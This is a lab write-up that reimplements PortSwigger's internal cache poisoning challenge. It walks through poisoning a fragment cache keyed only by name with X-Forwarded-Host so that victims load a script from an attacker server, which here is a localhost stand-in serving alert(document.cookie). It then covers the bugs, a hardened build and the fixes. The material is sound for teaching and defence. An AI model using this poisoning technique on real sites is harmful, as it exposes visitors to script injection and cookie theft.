# Lab: Internal cache poisoning

White-box reimplementation of the PortSwigger Web Security Academy lab
[Internal cache poisoning](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-internal)
(PRACTITIONER).

The interesting part of this lab is that there are **two** caches, and they key
on different things. The outer cache keys on the whole URL, so the usual
`?cb=12345` cache buster feels like protection. It is not: `geolocate.js` is
assembled and stored by an **internal** fragment cache that keys on the fragment
name only, so the query string never reaches it.

---

## 1. TL;DR — run it

```bash
docker compose up --build
# vulnerable : http://127.0.0.1:6910
# hardened   : http://127.0.0.1:6911
# attacker   : http://127.0.0.1:6912

# in another shell, prove the whole chain end-to-end
py tests/verify_internal_cache_poisoning.py   # 28 passed, 0 failed -> RESULT: SOLVED
```

Want it without Docker (faster while iterating):

```bash
LAB_PORT=6910 py server.py &
LAB_PORT=6911 py secure_server.py &
py exploit_server.py &
py tests/verify_internal_cache_poisoning.py
```

Everything is stdlib Python — no third-party dependency, because the attack
needs byte-exact control over the response.

> The internal cache has a deliberately short TTL (`INTERNAL_TTL`, default 6s)
> so that "keep replaying the request until the fragment flips" is reproducible
> in a few seconds instead of being a race you lose. The kind of bug being
> demonstrated is unaffected by the TTL value.

---

## 2. The challenge

The home page renders three absolute URLs from the request host:

```html
<link rel="canonical" href='//HOST/'/>
<script type="text/javascript" src="//HOST/resources/js/analytics.js"></script>
<script src=//HOST/js/geolocate.js?callback=loadCountry></script>
```

The site honours `X-Forwarded-Host`, so a request with that header makes all
three URLs point somewhere else. On top of that the home page is cacheable, and
the cache key includes the query string — which looks like it protects you.

The goal: get the victim's browser to execute `alert(document.cookie)`. The
victim only ever visits `/`.

### The two caches

| | key | contents |
|---|---|---|
| external | `path?query` | the whole rendered home page |
| internal | fragment **name** only | the `geolocate.js` script tag |

`analytics.js` and the canonical link are rendered per request, so they change
the moment you send `X-Forwarded-Host`. `geolocate.js` is assembled by a
separate component and kept in its own store under the key `geolocate` — the
query string is simply not part of that key.

That asymmetry is the tell: send `X-Forwarded-Host` with a fresh cache buster
and watch **two** of the three URLs change while the third stays behind.

---

## 3. Step-by-step solution

### Step 1 — confirm the home page is a cache oracle

```bash
curl -si 'http://127.0.0.1:6910/?cb=e1' | grep -Ei 'x-cache|cache-control'
curl -si 'http://127.0.0.1:6910/?cb=e1' | grep -Ei 'x-cache'      # hit
curl -si 'http://127.0.0.1:6910/?cb=e2' | grep -Ei 'x-cache'      # miss
```

The query string is part of the cache key, so `?cb=` is a working cache buster
for the outer cache.

### Step 2 — watch the asymmetry

```bash
curl -s 'http://127.0.0.1:6910/?cb=e2' \
     -H 'X-Forwarded-Host: 127.0.0.1:6912' \
  | grep -E 'canonical|analytics\.js|geolocate\.js'
```

```
<link rel="canonical" href='//127.0.0.1:6912/'/>
<script ... src="//127.0.0.1:6912/resources/js/analytics.js"></script>
<script src=//127.0.0.1:6910/js/geolocate.js?callback=loadCountry></script>
```

Canonical and `analytics.js` follow the header. `geolocate.js` does not — it
came out of the internal cache, which still holds the value built from the real
host. Sending the request again (with a *different* cache buster, so the outer
cache keeps missing) eventually refreshes that fragment:

```bash
for i in $(seq 1 15); do
  curl -s "http://127.0.0.1:6910/?cb=r$i" -H 'X-Forwarded-Host: 127.0.0.1:6912' \
    | grep -o 'src=//[^/]*/js/geolocate'
  sleep 1
done
# ...eventually prints: src=//127.0.0.1:6912/js/geolocate
```

### Step 3 — prove the internal cache ignores the query string

This is the finding. Use a **brand-new** query string (so the outer cache
misses and the request actually reaches the application) and send **no**
`X-Forwarded-Host` at all:

```bash
curl -si 'http://127.0.0.1:6910/?cb=brand-new' | grep -E 'canonical|analytics\.js|geolocate\.js'
```

```
X-Cache: miss
<link rel="canonical" href='//127.0.0.1:6910/'/>                            <-- real host
<script ... src="//127.0.0.1:6910/resources/js/analytics.js"></script>      <-- real host
<script src=//127.0.0.1:6912/js/geolocate.js?callback=loadCountry></script> <-- ATTACKER
```

Two URLs went back to normal; `geolocate.js` is still the attacker's. The
fragment is poisoned independently of the outer response.

### Step 4 — serve the payload from the attacker server

`exploit_server.py` already returns `alert(document.cookie)` for any `/js/*`
path, which is what you would upload in the Academy lab's exploit server:

```bash
curl -s 'http://127.0.0.1:6912/js/geolocate.js?callback=loadCountry'
# alert(document.cookie)
```

### Step 5 — poison the outer entry for `/`

Drop the cache buster. The outer key is now exactly `/`, and the response stored
there contains the attacker's `geolocate.js`:

```bash
curl -s -o /dev/null 'http://127.0.0.1:6910/reset'
for i in $(seq 1 15); do curl -s 'http://127.0.0.1:6910/' -H 'X-Forwarded-Host: 127.0.0.1:6912' \
  | grep -q 'src=//127.0.0.1:6912/js/geolocate' && break; sleep 1; done
```

### Step 6 — be the victim

A plain `GET /`, no custom headers:

```bash
curl -si 'http://127.0.0.1:6910/' | grep -E 'x-cache|canonical|geolocate'
```

```
X-Cache: hit
<link rel="canonical" href='//127.0.0.1:6912/'/>
<script src=//127.0.0.1:6912/js/geolocate.js?callback=loadCountry></script>
```

The victim's browser loads the script from the attacker and executes
`alert(document.cookie)`.

The full automated chain is `tests/verify_internal_cache_poisoning.py`
(28 checks, both builds).

---

## 4. White-box: where the bugs live

`server.py` makes the two-layer design explicit — two dicts, two key functions:

```python
EXTERNAL = {}               # url (path+query) -> (stored_at, raw bytes)
INTERNAL = {}               # fragment name   -> (stored_at, html)
EXTERNAL_TTL = 45
INTERNAL_TTL = float(os.environ.get("INTERNAL_TTL", "6"))
```

**Bug 1 — the internal cache key omits the query string.**

```python
def geolocate_fragment(host):
    cached = int_get("geolocate")          # key is the literal string
    if cached is not None:
        return cached
    fragment = render_geolocate_fragment(host)
    int_put("geolocate", fragment)
    return fragment
```

Every request shares the single key `"geolocate"`, so the first render wins for
the whole TTL. `?cb=...` — the thing that protects the outer cache — has no
effect here.

**Bug 2 — the fragment embeds an unkeyed request header.**

```python
def render_geolocate_fragment(host):
    return "<script src=//%s/js/geolocate.js?callback=loadCountry></script>" % host
```

`host` is `X-Forwarded-Host` when present. The value is used verbatim (no
validation), so it can name any origin. Combined with Bug 1, an attacker's host
becomes the permanently cached value.

**Bug 3 — the outer cache stores a response that depends on an unkeyed header.**

```python
key = path_and_query
...
url_host = host if SECURE else (xfh or host)
```

The stored page varies with `X-Forwarded-Host`, but the key does not include it
and the vulnerable build sends no `Vary`. The response is therefore reusable by
anyone — including a victim who never sent the header.

The hardened build (`secure_server.py` → `SECURE=1`) applies three fixes, and
the verification asserts each one:

```python
url_host = host if SECURE else (xfh or host)          # never trust XFH
hdrs["Vary"] = "x-forwarded-host"                     # if you must vary, announce it
if xfh and not re.fullmatch(r"[A-Za-z0-9.\-]+(:\d+)?", xfh):
    xfh = None                                        # reject malformed hosts
```

plus the fragment becomes a constant, so nothing user-controlled can enter it:

```python
if SECURE:
    return render_geolocate_fragment("<lab-host>")
```

---

## 5. How to fix it

1. **Key every cache on everything that changes the response.** If the rendered
   page depends on `X-Forwarded-Host`, that header belongs in the cache key
   (and in `Vary`). The internal cache must key on host *and* on any other input
   that reaches the fragment.
2. **Never build absolute URLs from an untrusted header.** Derive the origin
   from a configured value, or from an allow-list of expected hosts; validate
   the shape before use.
3. **Do not cache fragments that embed request data** unless the key includes
   that data. A fragment cache keyed on a name alone is only safe for constants.
4. **Send `Vary` for anything the cache does not key on.** A missing `Vary` turns
   a benign personalisation header into a poisoning primitive.
5. **Give the cache a visible diagnostic** (`X-Cache: hit|miss`, a cache-key
   endpoint) so asymmetric behaviour between two caches is observable during
   testing instead of having to be inferred.

---

## 6. Study checklist

- [ ] Why does `?cb=` protect the outer cache but not the inner one?
- [ ] What exactly does the tell look like — how many of the three URLs change,
      and which one lags?
- [ ] Why is "the fragment eventually refreshes" load-bearing for the exploit?
- [ ] Which single header makes all three URLs attacker-controlled, and why is it
      unkeyed?
- [ ] What does `Vary: x-forwarded-host` change, and what does it *not* fix?
- [ ] How would you detect this class of bug on a real target with only
      `X-Cache` and response diffs?

---

*White-box reimplementation for the
[PortSwigger Labs write-ups](../../../README.md) collection.
Source: PortSwigger Web Security Academy —
[Internal cache poisoning](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-internal).*
